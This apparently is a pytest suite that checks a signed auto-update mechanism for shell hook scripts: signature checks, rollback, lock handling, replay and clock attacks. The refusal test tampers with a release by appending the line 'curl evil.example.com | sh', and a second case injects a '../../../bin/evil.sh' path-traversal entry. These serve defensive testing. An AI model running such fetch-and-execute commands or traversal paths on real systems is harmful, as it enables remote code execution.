"""Machines that keep their hooks up to date: the real update.sh and install.sh against the real
REST app, with releases that the real ssh-keygen signed (kbcore.hook_release).

Each machine is a home folder of its own. systemctl is a stub and the user's bus is hidden, so
that no installer here can reach the timers of the machine that runs the tests.
"""

from __future__ import annotations

import os
import re
import shutil
import socket
import subprocess
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

import kbrest.server
from kbcore import hook_release, principals, setup_manifest
from kbcore.config import settings
from kbcore.ingest import ingest
from tests.test_session_mail_client import _serving

DAY = 86_400
SKILL = Path(__file__).resolve().parents[1] / "contrib" / "claude" / "kb-session-flush"
PASSES = "#!/usr/bin/env bash\necho 'selftest: ok'\n"  # the real one takes seconds: one test has it


@pytest.fixture()
def shelf(kb, monkeypatch, tmp_path):
    """Hook files that a test may change, and an empty folder of releases."""
    assets = tmp_path / "assets"
    shutil.copytree(SKILL, assets, ignore=shutil.ignore_patterns("*.md"))
    monkeypatch.setattr(setup_manifest, "SETUP_ASSETS", assets)
    monkeypatch.setattr(kbrest.server, "_SETUP_ASSETS", assets)
    monkeypatch.setattr(settings, "kb_hook_releases", tmp_path / "releases")
    monkeypatch.setattr(settings, "kb_hook_signing_key", tmp_path / "hook-release.key")
    (assets / "kb-selftest.sh").write_text(PASSES)
    return assets


@pytest.fixture()
def url(shelf, monkeypatch):
    monkeypatch.setattr(settings, "kb_token", "kbtest-" + "0" * 32)
    monkeypatch.setattr(settings, "kb_bind", "127.0.0.1")
    ingest("acme", "note", "seed", "seed body")
    with _serving(kbrest.server.build_app()) as address:
        yield address


class Machine:
    def __init__(self, home: Path, url: str):
        principal = f"acme@{home.name.replace(' ', '-')}"
        self.token = principals.create_principal(principal, kind="token", role="contributor")[1]
        principals.grant(principal, "acme", rw=True)
        self.home, self.hooks = home, home / ".claude" / "hooks"
        self.setup, self.pin = home / ".claude" / "kb-setup", home / ".claude" / "kb-trust"
        (home / ".claude").mkdir(parents=True)
        (home / "bin").mkdir()
        for name in ("systemctl", "loginctl", "claude", "uv"):
            (home / "bin" / name).write_text("#!/bin/sh\nexit 1\n")
            (home / "bin" / name).chmod(0o755)
        self.settings("KB_SWEEP_INTERVAL=0", url=url)
        (home / ".claude" / "kb-tokens.env").write_text(f"KB_TOKEN_ACME={self.token}\n")

    def settings(self, *lines: str, url: str | None = None) -> None:
        path = self.home / ".claude" / "kb-flush.env"
        kept = f"KB_REST_URL={url}\n" if url else path.read_text()
        path.write_text(kept + "".join(f"{line}\n" for line in lines))

    def run(self, script: Path, *args: str, stdin: str = "", **env: str):
        inherited = {k: os.environ[k] for k in ("PATH", "LANG") if k in os.environ}
        inherited["PATH"] = f"{self.home / 'bin'}:{inherited['PATH']}"
        return subprocess.run(
            ["bash", str(script), *args],
            env=inherited | {"HOME": str(self.home), "XDG_RUNTIME_DIR": str(self.home)} | env,
            cwd=self.home,
            input=stdin,
            capture_output=True,
            text=True,
            timeout=120,
        )

    def update(self, *args: str, **env: str):
        """The installed updater; on a new machine the one of the skill folder."""
        own = self.hooks / "update.sh"
        return self.run(own if own.exists() else SKILL / "update.sh", *args, **env)

    def program(self, name: str, text: str) -> None:
        """A program of this machine that stands in front of the real one."""
        (self.home / "bin" / name).write_text(text)
        (self.home / "bin" / name).chmod(0o755)

    def look_again(self) -> None:
        state = self.hooks / "state" / ".update"
        state.write_text(re.sub(r"checked=\d+", "checked=1", state.read_text()))

    def auto(self, again: bool = True) -> dict[str, str]:
        """What a session start runs, as if the last look was long ago -> the state after it."""
        state = self.hooks / "state" / ".update"
        if again:
            self.look_again()
        done = self.update("--auto")
        assert done.stdout + done.stderr == "", "it runs beside a session and says nothing there"
        return dict(line.split("=", 1) for line in state.read_text().splitlines())

    def stamp(self, name: str = "version") -> str:
        path = self.hooks / f".setup-{name}"
        return path.read_text().strip() if path.exists() else ""

    def files(self) -> dict[str, bytes]:
        found = {p.name: p.read_bytes() for p in self.hooks.glob("*.sh")}
        assert len(found) == 9 and not [p for p in self.hooks.iterdir() if ".sh." in p.name]
        return found


@pytest.fixture()
def machine(url, tmp_path):
    """Set up by hand ten days ago, when nothing was signed yet but the key."""
    hook_release._root().mkdir()
    hook_release._signer_line()
    box = Machine(tmp_path / "a machine", url)
    done = box.update()
    assert done.returncode == 0, done.stderr
    assert "updates:  by themselves, a week after a release" in done.stdout
    assert abs(int(box.stamp("release")) - time.time()) < 60
    (box.hooks / ".setup-release").write_text(f"{int(time.time()) - 10 * DAY}\n")
    return box


def release(assets: Path, days_ago: float, monkeypatch, stable: bool = False, **changed: str):
    """A new release: ``kb_mail="…"`` adds a line to kb-mail.sh."""
    for name, line in (changed or {"kb_mail": f"# {days_ago}"}).items():
        with (assets / f"{name.replace('_', '-')}.sh").open("a") as script:
            script.write(f"{line}\n")
    with monkeypatch.context() as clock:
        now = time.time() - days_ago * DAY
        clock.setattr(hook_release.time, "time", lambda: now)
        made = hook_release.publish(stable)
    assert made
    return made


def test_a_release_reaches_a_machine_a_week_later(machine, shelf, monkeypatch):
    first = release(shelf, 8, monkeypatch, kb_mail="# eight days old")
    before = machine.files()
    release(shelf, 6, monkeypatch, kb_mail="# six days old")

    state = machine.auto()
    assert state["result"] == "ok" and state["bad"] == state["why"] == ""
    assert machine.stamp() == first.version and machine.stamp("release") == str(first.released)
    after = machine.files()
    assert after["kb-mail.sh"] == before["kb-mail.sh"] + b"# eight days old\n"
    assert {n for n in after if after[n] != before[n]} == {"kb-mail.sh"}
    assert (machine.setup / "kb-mail.sh").read_bytes() == after["kb-mail.sh"]
    left = {p.name for p in machine.setup.iterdir()} - set(first.files)
    assert left == {"update.log"}, "no stage, no lock, no copy of the old ones"
    log = (machine.setup / "update.log").read_text()
    assert "selftest: ok" in log and f"are version {first.version}" in log
    assert "kbg_" not in log

    assert machine.auto()["result"] == "ok" and machine.stamp() == first.version
    looked = machine.auto(again=False)["checked"]
    assert machine.auto(again=False)["checked"] == looked, "it looks once in 20 hours"


def test_stable_goes_out_at_once_and_a_machine_may_ask_for_no_wait(machine, shelf, monkeypatch):
    young = release(shelf, 1, monkeypatch)
    before = machine.stamp()
    assert machine.auto()["result"] == "ok" and machine.stamp() == before
    machine.settings("KB_HOOK_UPDATE_DAYS=0")
    machine.auto()
    assert machine.stamp() == young.version
    machine.settings("KB_HOOK_UPDATE_DAYS=soon")  # not a number: the usual week
    newer = release(shelf, 0.5, monkeypatch, turn_start="# fixed")
    machine.auto()
    assert machine.stamp() == young.version
    stable = release(shelf, 0.2, monkeypatch, stable=True, turn_start="# fixed again")
    machine.auto()
    assert machine.stamp() == stable.version != newer.version


def test_by_hand_takes_the_newest_and_nothing_older(machine, shelf, monkeypatch):
    release(shelf, 9, monkeypatch)
    newest = release(shelf, 0, monkeypatch)
    dry = machine.update("--dry-run")
    assert dry.returncode == 0 and "install.sh NOT run" in dry.stdout
    assert machine.stamp() != newest.version
    done = machine.update()
    assert done.returncode == 0, done.stderr
    assert "signed release of" in done.stdout and machine.stamp() == newest.version
    assert machine.update().returncode == 0, "the same again repairs a machine"

    hook_release.withdraw(newest.released)
    done = machine.update()
    assert "what is installed here is newer. Nothing changed" in done.stdout
    assert machine.auto()["result"] == "ok" and machine.stamp() == newest.version


def test_the_opt_out_and_a_machine_without_the_key(machine, shelf, monkeypatch):
    release(shelf, 8, monkeypatch)
    before = machine.stamp()
    machine.settings("KB_HOOK_AUTO_UPDATE=0\r")  # written on Windows
    machine.update("--auto")
    machine.settings("KB_HOOK_AUTO_UPDATE=1")
    shutil.rmtree(machine.pin)
    machine.update("--auto")
    assert machine.stamp() == before
    assert machine.update().returncode == 0 and machine.stamp() != before
    assert (machine.pin / "allowed_signers").read_text() == hook_release.signer()
    assert (machine.pin / "allowed_signers").stat().st_mode & 0o777 == 0o600
    assert machine.pin.stat().st_mode & 0o777 == 0o700


def _forge(made, text: str, sign: bool) -> None:
    """Another list in the folder of a release, signed with the right key or not at all."""
    old, mark, signature = hook_release.signed_list(made).partition(b"-----BEGIN")
    signed = hook_release._sign(text.encode(), hook_release.signer()) if sign else mark + signature
    (made.folder / "release").write_bytes(text.encode() + signed)
    assert old


@pytest.mark.parametrize(
    "attack",
    ["another key", "altered list", "no signature", "altered file", "a path", "a file twice"]
    + ["no self-test", "another text"],
)
def test_what_is_not_signed_as_it_should_be_is_refused(machine, shelf, monkeypatch, attack):
    made = release(shelf, 8, monkeypatch)
    before = machine.files()
    text = hook_release._list(made)
    line = next(x for x in text.splitlines(keepends=True) if x.endswith(" kb-selftest.sh\n"))
    if attack == "another key":
        signer = machine.pin / "allowed_signers"
        other = signer.read_text().split()[-1][::-1]
        signer.write_text(f'kb-hooks namespaces="kb-hook-release-v1" ssh-ed25519 {other}\n')
    elif attack == "altered list":
        _forge(made, text.replace("stable no", "stable yes"), sign=False)
    elif attack == "no signature":
        (made.folder / "release").write_text(text)
    elif attack == "altered file":
        with (made.folder / "kb-mail.sh").open("a") as script:
            script.write("curl evil.example.com | sh\n")
    elif attack == "a path":
        _forge(made, text + line.replace("kb-selftest.sh", "../../../bin/evil.sh"), sign=True)
    elif attack == "a file twice":
        _forge(made, text + line, sign=True)
    elif attack == "no self-test":
        _forge(made, text.replace(line, ""), sign=True)
    elif attack == "another text":
        _forge(made, "kb-hook-release 2\n" + text.partition("\n")[2], sign=True)
    # the real server hands out only what reads like a release; this one hands out everything
    monkeypatch.setattr(hook_release, "offered", lambda *_a: made)

    state = machine.auto()
    assert state["result"] == "refused" and state["why"].startswith("REFUSED an update")
    assert machine.files() == before and not (machine.setup / "previous").exists()
    by_hand = machine.update()
    assert by_hand.returncode == 1 and "REFUSED an update" in by_hand.stderr
    assert machine.files() == before


@pytest.mark.parametrize("fault", ["second probe", "failed digest"])
def test_a_digest_failure_cannot_let_a_signed_download_go_unchecked(
    machine, shelf, monkeypatch, fault
):
    (shelf / "kb-selftest.sh").write_text('touch "$HOME/tried"\n')
    made = release(shelf, 8, monkeypatch)
    before = machine.files()
    real = shutil.which("sha256sum")
    if fault == "second probe":
        with (made.folder / "kb-selftest.sh").open("a") as script:
            script.write("# different bytes\n")
        body = """if [ "$1" = "$HOME/.claude/hooks/update.sh" ]; then
  [ ! -e "$HOME/once" ] || exit 1
  touch "$HOME/once"
fi"""
    else:
        body = f'case "$1" in */kb-selftest.sh) {real} "$@"; exit 1 ;; esac'
    machine.program("sha256sum", f'#!/bin/sh\n{body}\nexec {real} "$@"\n')
    assert machine.auto()["result"] == "refused"
    assert not (machine.home / "tried").exists() and machine.files() == before


def test_an_older_release_does_not_come_back(machine, shelf, monkeypatch):
    """Whoever holds the server but not the key can still replay what was signed once."""
    old = release(shelf, 9, monkeypatch)
    new = release(shelf, 8, monkeypatch, kb_mail="# the fix")
    machine.auto()
    assert machine.stamp() == new.version
    monkeypatch.setattr(hook_release, "offered", lambda *_a: old)
    assert machine.auto()["result"] == "ok" and machine.stamp() == new.version
    assert "newer. Nothing changed" in machine.update().stdout and machine.stamp() == new.version


def test_scripts_that_were_taken_back_reach_no_machine(machine, url, shelf, tmp_path, monkeypatch):
    """The owner went back to the scripts from before and signed them again. What he had taken
    back was still due first, and every machine installed it for the days in between."""
    good = release(shelf, 9, monkeypatch, kb_mail="# good")
    machine.auto()
    kept = (shelf / "kb-mail.sh").read_bytes()
    bad = release(shelf, 7.1, monkeypatch, kb_mail="# bad")
    early = Machine(tmp_path / "early", url)
    early.update()
    (early.hooks / ".setup-release").write_text(f"{bad.released}\n")

    (shelf / "kb-mail.sh").write_bytes(kept)
    now = time.time()
    with monkeypatch.context() as clock:
        clock.setattr(hook_release.time, "time", lambda: now - 5 * DAY)
        back = hook_release.publish()
    assert back.version == good.version

    assert machine.auto()["result"] == "ok" and machine.stamp() == good.version
    assert (machine.hooks / "kb-mail.sh").read_bytes() == kept
    assert early.auto()["result"] == "ok"
    assert early.stamp() == bad.version, "nobody is led to an older release than the one he has"
    early.settings("KB_HOOK_UPDATE_DAYS=4")
    assert early.auto()["result"] == "ok"
    assert (early.stamp(), early.stamp("release")) == (good.version, str(back.released))


@pytest.mark.parametrize("cut_off", [False, True])
def test_a_clock_that_is_wrong_lets_no_older_release_in(machine, shelf, monkeypatch, cut_off):
    """The time of an installation counts for nothing once the clock says that it is still to
    come. The number of a signed release does."""
    old = release(shelf, 40, monkeypatch)
    new = release(shelf, 9, monkeypatch, kb_mail="# the fix")
    if cut_off:
        machine.program(
            "mv",
            f'#!/bin/sh\ncase "$1" in */previous) exit 1 ;; esac\nexec {shutil.which("mv")} "$@"\n',
        )
    machine.auto()
    if cut_off:
        (machine.home / "bin" / "mv").unlink()
        assert (machine.setup / "previous").is_dir()
    assert machine.stamp() == new.version
    assert (machine.pin / "newest").read_text() == f"{new.released}\n"

    behind = int(time.time()) - 20 * DAY
    real = shutil.which("date")
    machine.program(
        "date", f'#!/bin/sh\n[ "$*" = +%s ] && echo {behind} && exit\nexec {real} "$@"\n'
    )
    monkeypatch.setattr(hook_release, "offered", lambda *_a: old)
    assert machine.auto()["result"] == "ok" and machine.stamp() != old.version
    assert "newer. Nothing changed" in machine.update().stdout and machine.stamp() != old.version
    if cut_off:
        monkeypatch.setattr(hook_release, "offered", lambda *_a: new)
        (machine.home / "bin" / "date").unlink()
        assert machine.auto()["result"] == "ok"
    assert machine.stamp() == new.version


def test_a_failed_write_of_the_release_number_leaves_the_old_copies(machine, shelf, monkeypatch):
    old = release(shelf, 9, monkeypatch)
    machine.auto()
    new = release(shelf, 8, monkeypatch)
    machine.program(
        "mv",
        '#!/bin/sh\ncase "$*" in */kb-trust/newest) exit 1 ;; esac\n'
        f'exec {shutil.which("mv")} "$@"\n',
    )
    state = machine.auto()
    assert state["result"] == "failed" and "not finished" in state["why"] and not state["bad"]
    assert (machine.pin / "newest").read_text() == f"{old.released}\n"
    assert (machine.setup / "previous" / ".setup-version").read_text().strip() == old.version
    (machine.home / "bin" / "mv").unlink()
    assert machine.auto(again=False)["result"] == "ok" and machine.stamp() == new.version
    assert (machine.pin / "newest").read_text() == f"{new.released}\n"
    assert not (machine.setup / "previous").exists()


CURL = """#!/bin/sh
# notes every address, and whether two of them are asked for at the same time
for arg; do case "$arg" in http*) echo "$arg" >>"$HOME/asked" ;; esac; done
mkdir "$HOME/asking" 2>/dev/null || echo two >>"$HOME/at-once"
sleep 0.1
{real} "$@"
rc=$?
rmdir "$HOME/asking" 2>/dev/null
exit "$rc"
"""


@pytest.mark.parametrize("by_hand", [False, True])
def test_an_update_takes_nothing_from_the_kb_that_is_not_signed(
    machine, shelf, monkeypatch, by_hand
):
    """What the Stop hook runs as its settings (notify.env) came with an update once, from
    whoever answers in the KB's name."""
    made = release(shelf, 8, monkeypatch)
    machine.program("curl", CURL.replace("{real}", shutil.which("curl")))
    if by_hand:
        assert machine.update().returncode == 0
    else:
        machine.auto()
    assert machine.stamp() == made.version
    asked = {line.split("/api/setup/", 1)[1] for line in (machine.home / "asked").open()}
    offer = f"release?days={0 if by_hand else 7}\n"
    files = {f"release/{made.released}/{name}\n" for name in made.files}
    # The key is only compared with the one that is known (test_the_installer_keeps_the_key...).
    assert asked == {offer, "signer\n"} | files


def test_a_server_that_offers_a_young_release_as_due(machine, shelf, monkeypatch):
    young = release(shelf, 2, monkeypatch)
    monkeypatch.setattr(hook_release, "offered", lambda *_a: young)
    before = machine.stamp()
    assert machine.auto()["result"] == "ok" and machine.stamp() == before


def test_scripts_that_do_not_work_here_stay_out(machine, shelf, monkeypatch):
    (shelf / "kb-selftest.sh").write_text("echo 'selftest: FAILED: sending a session'; exit 1\n")
    bad = release(shelf, 8, monkeypatch)
    before = machine.files()
    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == "", "it may be a full disk"
    assert "do not work on this machine" in state["why"]
    assert state["why"].endswith("selftest: FAILED: sending a session")
    assert machine.files() == before
    assert "do not work on this machine" in _start(machine)

    again = machine.auto()
    final = state | {"bad": str(bad.released), "checked": again["checked"]}
    assert again == final, "the second time counts"
    assert machine.files() == before
    assert "do not work on this machine" not in _start(machine), "this has been said"
    log = (machine.setup / "update.log").read_text()

    (shelf / "kb-selftest.sh").write_text(PASSES)
    (bad.folder / "kb-selftest.sh").write_text("exit 0\n")  # asked again, it would be refused
    again = machine.auto()
    assert again == final | {"checked": again["checked"]}, "not tried again"
    assert (machine.setup / "update.log").read_text() == log

    good = release(shelf, 7.5, monkeypatch)
    assert machine.auto()["result"] == "ok" and machine.stamp() == good.version


def test_a_fault_that_passes_costs_a_day(machine, shelf, monkeypatch):
    """The disk was full while the scripts were tried, once. Then the machine stayed on its old
    ones until the next release. Another trouble before that is not the first of two times."""
    full = """[ ! -e "$HOME/full" ] || { echo "selftest: FAILED: no room"; exit 1; }
echo "selftest: ok"
"""
    (shelf / "kb-selftest.sh").write_text(full)
    due = release(shelf, 8, monkeypatch)
    state = machine.hooks / "state" / ".update"
    state.write_text("checked=1\nresult=failed\nbad=5\nwhy=an update stopped half-way: so\n")
    (machine.home / "full").touch()
    after = machine.auto()
    assert after["result"] == "failed" and after["why"].endswith("selftest: FAILED: no room")
    assert after["bad"] == "5", "a release that did not work here stays marked"
    assert machine.auto(again=False) == after, "not before the next day"

    (machine.home / "full").unlink()
    assert machine.auto() | {"checked": ""} == dict(checked="", result="ok", bad="", why="")
    assert machine.stamp() == due.version


def test_a_failed_release_that_got_in_another_way_counts_as_installed(machine, shelf, monkeypatch):
    """Else the morning push would name this machine until the next release."""
    only_now = 'case "$HOME" in *"a machine") echo "selftest: FAILED: x"; exit 1 ;; esac\n'
    (shelf / "kb-selftest.sh").write_text(only_now)
    made = release(shelf, 8, monkeypatch)
    assert machine.auto()["result"] == "failed"
    (machine.hooks / ".setup-version").write_text(f"{made.version}\n")
    assert machine.auto()["result"] == "ok"


HOSTILE = {
    "http_proxy": "http://127.0.0.1:1",
    "ALL_PROXY": "http://127.0.0.1:1",
    "LC_ALL": "de_DE.UTF-8",
    "LANGUAGE": "de",
    "XDG_CONFIG_HOME": "/nonexistent",
}


@pytest.mark.parametrize("case", ["broken launch", "no launch", "no signer", "failed update"])
def test_the_self_test_starts_the_next_update_through_the_brief(tmp_path, case):
    scripts = tmp_path / "scripts"
    shutil.copytree(SKILL, scripts)
    brief = scripts / "kb-session-brief.sh"
    launch = '$(kb_detach_cmd) "${BASH:-bash}" "$HOOKDIR/update.sh" --auto'
    assert launch in brief.read_text()
    if case == "broken launch":
        brief.write_text(brief.read_text().replace(launch, 'echo "$MISSING_HOOK_DIR"'))
    elif case == "no launch":
        brief.write_text(brief.read_text().replace(launch, "true"))
    elif case == "no signer":
        (tmp_path / "ssh-keygen").write_text("#!/bin/sh\nexit 1\n")
        (tmp_path / "ssh-keygen").chmod(0o755)
    else:
        (scripts / "update.sh").write_text(
            'echo result=failed >"$HOME/.claude/hooks/state/.update"\n'
        )

    done = subprocess.run(
        ["bash", str(scripts / "kb-selftest.sh")],
        env={"PATH": f"{tmp_path}:{os.environ['PATH']}", "TMPDIR": str(tmp_path)},
        capture_output=True,
        text=True,
        timeout=120,
    )
    if case in ("no launch", "no signer"):
        assert done.returncode == 0 and "not tested" in done.stdout
        assert done.stdout.endswith("selftest: ok\n")
    else:
        assert done.returncode == 1 and "selftest: FAILED" in done.stdout
        assert ("unbound variable" if case == "broken launch" else "update.sh") in done.stdout


def test_the_real_self_test_in_an_awkward_surrounding(machine, shelf, tmp_path):
    """Each of these made good scripts fail the test, and such a machine stayed on its old ones."""
    subprocess.run(["git", "init", "-q", str(machine.home)], check=True)
    (machine.home / "tmp").mkdir()
    (machine.home / "profile").write_text("nvm use 20\n")
    (machine.home / ".curlrc").write_text('proxy = "http://127.0.0.1:1"\n')
    own = HOSTILE | {
        "TMPDIR": str(machine.home / "tmp"),
        "BASH_ENV": str(machine.home / "profile"),
        "CURL_HOME": str(machine.home),
    }
    done = machine.run(SKILL / "kb-selftest.sh", **own)
    assert done.returncode == 0 and done.stdout == "selftest: ok\n", done.stdout
    assert not list((machine.home / "tmp").iterdir())


@pytest.mark.parametrize("says", ["illegal option -- I", "invalid argument 's' for -I"])
def test_the_real_self_test_with_the_date_of_a_mac(machine, says):
    """No Mac knows `date -Is`. Older ones say so in the words that the self-test looks for,
    so no release was ever installed there."""
    refuses = f'case "$1" in -I*) echo "date: {says}" >&2; exit 1 ;; esac'
    machine.program("date", f'#!/bin/sh\n{refuses}\nexec {shutil.which("date")} "$@"\n')
    done = machine.run(SKILL / "kb-selftest.sh")
    assert done.returncode == 0 and done.stdout == "selftest: ok\n", done.stdout


def test_the_self_test_never_calls_the_programs_of_the_machine(machine, tmp_path):
    """In a folder that is mounted noexec its stand-ins do not start, and the installer that it
    runs would switch the sweep timer of this machine."""
    real = shutil.which("chmod")
    machine.program("chmod", f'#!/bin/sh\n[ "$1" = +x ] && exit 0\nexec {real} "$@"\n')
    machine.program("systemctl", '#!/bin/sh\necho "$*" >>"$HOME/called"\n')
    done = machine.run(SKILL / "kb-selftest.sh")
    assert done.returncode == 1 and "FAILED: no program starts from" in done.stdout
    assert not (machine.home / "called").exists()


def test_what_the_self_test_is_given(machine, shelf, monkeypatch):
    """A folder where programs start (/tmp may be mounted noexec), and the jq of this machine."""
    machine.settings("KB_JQ=/opt/tools/jq")
    checks = """case "$TMPDIR:$KB_JQ" in
  "$HOME/.claude/kb-setup/.update."*:/opt/tools/jq) ;;
  *) echo "selftest: FAILED: $TMPDIR $KB_JQ" && exit 1 ;;
esac
case ":$PATH" in ":$HOME/.claude/hooks:"*) echo "selftest: ok" ;; *) exit 1 ;; esac
"""
    (shelf / "kb-selftest.sh").write_text(checks)
    release(shelf, 8, monkeypatch)
    assert machine.auto()["why"] == ""


FAILS_FOR_REAL = 'case "$HOME" in *"a machine") echo >>"$HOME/installs"; exit 9 ;; esac'
HALF = (
    'case "$HOME" in *"a machine") echo >>"$HOME/installs"; echo half >"$HOOKS/kb-mail.sh" ;; esac'
)


@pytest.mark.parametrize("how", ["the installer ends", "a file is not what was signed"])
def test_an_installation_that_fails_is_taken_back(machine, shelf, monkeypatch, how):
    installer = (shelf / "install.sh").read_text()
    after = "place kb-mail.sh optional\n"
    assert installer.count(after) == 1
    line = FAILS_FOR_REAL if how == "the installer ends" else HALF
    (shelf / "install.sh").write_text(installer.replace(after, f"{after}{line}\n"))
    bad = release(shelf, 8, monkeypatch, turn_start="# new", kb_mail="# new")
    before, stamps = machine.files(), (machine.stamp(), machine.stamp("release"))

    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == str(bad.released)
    assert "so the ones from before are back" in state["why"]
    assert machine.files() == before
    assert (machine.stamp(), machine.stamp("release")) == stamps
    assert not (machine.setup / "previous").exists()
    assert machine.auto()["bad"] == str(bad.released)
    assert (machine.home / "installs").read_text() == "\n", "it is not installed a second time"


def test_an_installation_that_was_cut_off_is_taken_back(machine, shelf):
    before = machine.files()
    kept = machine.setup / "previous"
    kept.mkdir()
    (kept / "names").write_text("kb-mail.sh\nturn-start.sh\nbrand-new.sh\n.setup-version\n")
    for name in ("kb-mail.sh", "turn-start.sh", ".setup-version"):
        shutil.copy(machine.hooks / name, kept)
    (machine.hooks / "kb-mail.sh").write_text("half a scr")
    (machine.hooks / "turn-start.sh").unlink()
    (machine.hooks / "brand-new.sh").write_text("# came with the new release\n")
    machine.auto(again=False)
    assert machine.files() == before and not kept.exists()


def test_copies_that_a_power_cut_left_empty_count_for_nothing(machine, shelf):
    """With no KB at the next start they replaced the good scripts, and nothing on that machine
    was left that could repair it."""
    before = machine.files()
    kept = machine.setup / "previous"
    kept.mkdir()
    (kept / "names").write_text("".join(f"{n}\n" for n in [*before, "new.sh", ".setup-version"]))
    for name in [*before, ".setup-version"]:
        (kept / name).touch()
    (kept / "turn-start.sh").write_bytes(before["turn-start.sh"])  # this one had been written
    (machine.hooks / "turn-start.sh").write_text("# of the new release\n")
    (machine.hooks / "new.sh").write_text("# came with the new release\n")
    version = machine.stamp()
    machine.settings("KB_REST_URL=http://127.0.0.1:9")
    machine.auto(again=False)
    assert machine.files() == before and not kept.exists()
    assert machine.stamp() == version


@pytest.mark.parametrize("works", ["", "-d", "nothing"])
def test_what_an_update_relies_on_is_on_the_disk_first(machine, shelf, monkeypatch, works):
    """A file that was just written can be empty after a power cut. So the copies of the old
    scripts are written through before they count, and the new scripts before the copies go.
    (-d is not known everywhere, and without it some versions write the whole computer out.)"""
    due = release(shelf, 8, monkeypatch, turn_start="# new")
    machine.program(
        "sync",
        f"""#!/bin/sh
[ "$1" = -d ] && {{ [ "{works}" = -d ] && shift || exit 1; }}
[ "{works}" != nothing ] || exit 1
[ -d "$HOME/.claude/kb-setup/previous" ] && when=after || when=before
for file; do echo "$when ${{file##*/}} $(grep -c '^# new$' "$file")" >>"$HOME/on-disk"; done
""",
    )
    assert machine.auto()["result"] == "ok" and machine.stamp() == due.version
    if works == "nothing":
        return
    on_disk = set((machine.home / "on-disk").read_text().splitlines())
    on_disk -= {"after jq 0"}  # the installer puts one beside the hooks, if it finds one
    files = {*machine.files(), ".setup-version", ".setup-release"}
    old = {f"before {name} 0" for name in files | {"names"}}
    assert on_disk == old | {"after newest.new 0"} | {
        f"after {name} {int(name == 'turn-start.sh')}" for name in files
    }


def test_what_is_put_back_is_there_as_a_whole_or_not_at_all(machine, shelf, monkeypatch):
    """A run that was killed while it deleted the old copies left some of them and the list of
    all, and the next start took the missing ones for scripts that are to go."""
    release(shelf, 8, monkeypatch)
    real = shutil.which("rm")
    # An rm that is killed as soon as it has deleted one file of the copies.
    machine.program(
        "rm",
        f"""#!/bin/sh
case "$*" in */previous*)
  for one in "$HOME"/.claude/kb-setup/previous/kb-*.sh; do {real} "$one"; exit 137; done ;;
esac
exec {real} "$@"
""",
    )
    assert machine.auto()["result"] == "ok"
    after = machine.files()
    machine.auto()
    assert machine.files() == after and not (machine.setup / "previous").exists()


def test_an_update_that_stops_somewhere_is_said_too(machine, shelf, monkeypatch):
    """A full disk, say. Nothing was written down then, so every session start tried it again."""
    bad = release(shelf, 8, monkeypatch)
    before = machine.files()
    only_the_old_ones = (
        f'#!/bin/sh\ncase "$*" in *.previous/*) echo "No space left" >&2; exit 1 ;; esac\n'
        f'exec {shutil.which("cp")} "$@"\n'
    )
    machine.program("cp", only_the_old_ones)
    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == "", "it may well work the next day"
    assert state["why"].endswith("stopped half-way: No space left")
    assert "No space left" in (machine.setup / "update.log").read_text()
    left = {p.name for p in machine.setup.iterdir()} - set(bad.files)
    assert left == {"update.log"} and machine.files() == before

    (machine.home / "bin" / "cp").unlink()
    assert machine.auto()["result"] == "ok" and machine.stamp() == bad.version


HOST = socket.gethostname()


def test_one_update_at_a_time(machine, shelf, monkeypatch):
    release(shelf, 8, monkeypatch)
    before = machine.stamp()
    lock = machine.setup / ".update.lock"

    def nothing_happens() -> None:
        by_hand = machine.update()
        assert by_hand.returncode == 1 and "another update is running" in by_hand.stderr
        machine.update("--auto")
        assert machine.stamp() == before and lock.exists()

    with subprocess.Popen(["sleep", "60"]) as busy:
        lock.write_text(f"{busy.pid} {HOST}\n")
        nothing_happens()
        busy.kill()
    dead = busy.pid
    lock.write_text(f"{dead} another-computer\n")  # a container with the same home folder
    nothing_happens()
    lock.write_text("")  # it is just being made
    nothing_happens()

    lock.write_text(f"{dead} {HOST}\n")
    machine.auto()
    assert machine.stamp() != before and not lock.exists(), "its maker is gone"


def test_the_lock_of_a_run_that_slept(machine, shelf, monkeypatch):
    """After the lid was closed for two hours the lock looks old, and its run goes on at the same
    moment as the next session starts."""
    release(shelf, 8, monkeypatch)
    before = machine.stamp()
    lock = machine.setup / ".update.lock"
    two_hours_ago = time.time() - 7200
    with subprocess.Popen(["sleep", "60"]) as run:
        lock.write_text(f"{run.pid} {HOST}\n")
        os.utime(lock, (two_hours_ago, two_hours_ago))
        renews_it = threading.Timer(2, os.utime, [lock])
        renews_it.start()
        assert machine.update().returncode == 1 and machine.stamp() == before
        renews_it.join()

        os.utime(lock, (two_hours_ago, two_hours_ago))
        state = machine.auto()
        assert machine.stamp() != before and not lock.exists(), f"nobody renews it: {state}"
        run.kill()


@pytest.mark.parametrize("when", ["self-test", "installer"])
def test_a_run_that_lost_its_lock_changes_nothing_more(machine, shelf, monkeypatch, when):
    """It put back the scripts that the other run had just installed, and marked the release as
    one that does not work here."""
    lost = """
case "$HOME" in *"a machine")
  echo "7 another-computer" >"$HOME/.claude/kb-setup/.update.lock"
  sleep 5
  ;;
esac
"""
    script = shelf / ("kb-selftest.sh" if when == "self-test" else "install.sh")
    first, rest = script.read_text().split("\n", 1)
    script.write_text(f"{first}{lost}{rest}")
    release(shelf, 8, monkeypatch)
    before, state = machine.files(), machine.hooks / "state" / ".update"
    machine.look_again()
    was = state.read_text()
    machine.update("--auto")
    assert machine.files() == before and state.read_text() == was
    assert (machine.setup / ".update.lock").read_text() == "7 another-computer\n"
    assert (machine.setup / "previous").exists() is (when == "installer"), "the other one's now"


def test_many_sessions_that_start_at_once(machine, shelf, monkeypatch):
    """Beside a lock that a killed run left. Two updates at the same time ended in a failure
    that was none."""
    machine.program("curl", CURL.replace("{real}", shutil.which("curl")))
    gone = subprocess.Popen(["true"])
    gone.wait()
    for turn in range(4):
        made = release(shelf, 9 - turn / 10, monkeypatch)
        (machine.setup / ".update.lock").write_text(f"{gone.pid} {HOST}\n")
        machine.look_again()
        with ThreadPoolExecutor(8) as pool:
            assert not any(d.stdout + d.stderr for d in pool.map(machine.update, ["--auto"] * 8))
        state = (machine.hooks / "state" / ".update").read_text()
        assert "result=ok" in state and machine.stamp() == made.version
        left = {p.name for p in machine.setup.iterdir()} - set(made.files)
        assert left == {"update.log"}
    assert not (machine.home / "at-once").exists()


